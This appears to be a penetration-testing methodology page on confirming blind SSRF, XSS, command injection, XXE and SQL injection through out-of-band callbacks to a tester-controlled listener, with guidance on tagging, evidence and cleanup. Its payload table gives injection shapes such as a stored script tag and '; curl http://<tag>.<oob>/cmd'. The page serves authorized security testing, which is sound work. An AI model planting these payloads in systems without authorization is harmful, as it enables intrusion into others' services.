# Out-of-band (OOB) confirmation

Blind SSRF, blind XSS, blind command injection, and blind XXE require a callback
to the tester. A DNS lookup alone is weak evidence; a full HTTP request with a
unique path and a response is strong.

## Setup

Use an approved interaction service or a listener you control:

```bash
# Example with interactsh-client (store logs inside the engagement workspace)
interactsh-client -v -o raw/oob.log
```

Record:

- the domain/URL;
- the session id;
- the start time;
- the owner (your run);
- the cleanup plan.

Tag every payload with the engagement slug and a unique subdomain or path
segment so a callback identifies the exact program and test (even when running
multiple programs in parallel):

```
http://<engagement>-<tag>-<random>.<oob-domain>/<surface>/<intent>
```

Do not reuse a tag across tests or share an un-namespaced OOB listener across
parallel engagements; a collision destroys attribution.

## Payload shapes

| Class | Payload shape | Confirmation |
|---|---|---|
| SSRF | `http://<tag>.<oob>/ssrf` in a URL/webhook/import field | HTTP request from the target's egress with the tag |
| Blind XSS | `<script src=//<tag>.<oob>/x></script>` planted in a stored field | Browser User-Agent request when an admin views it |
| Blind command injection | `; curl http://<tag>.<oob>/cmd` | HTTP request from the target server |
| Blind XXE | external DTD or entity pointing at `<tag>.<oob>` | HTTP request from the XML parser |
| Blind SQLi | OOB DNS/HTTP via a DB-specific function | Callback with the extracted marker |

## What is not confirmation

- A DNS lookup alone (the resolver may have fetched it, or a security scanner).
- A callback from your own IP or from a browser you control.
- A request with no unique tag.
- A 200/500 on the injection request without a callback.
- A WAF block page.

## What is confirmation

- The callback log shows the unique tag, the expected path, a timestamp after the
  payload was sent, and a source consistent with the target's egress (not your
  machine).
- For blind XSS, the User-Agent is a browser and the callback arrives when the
  stored value is rendered.
- For SSRF, the request line and headers show the target's server-side client.

## Polling

- Poll at a sensible interval; do not hammer the callback service.
- Keep the listener open for stored/blind payloads longer (hours, not minutes).
- Record the poll window and the final count.
- If no callback arrives, state the window and the payload; do not call the class
  "not vulnerable" if the listener was broken.

## Cleanup

- Stop the listener and remove the OOB session.
- Remove or neutralize stored payloads on researcher-owned objects.
- Record the exact payloads planted and the cleanup result.
- Do not leave a live callback or a stored script behind.

## Evidence

Save:

- the payload and the exact request;
- the callback log line (timestamp, source, path, User-Agent);
- a screenshot of the callback UI if it helps;
- the control (same payload with a benign domain, or no callback from a random
  tag).

Redact your OOB domain if the report will be public? No: it is infrastructure,
not a secret, but do not expose private credentials. Keep the tag and path.
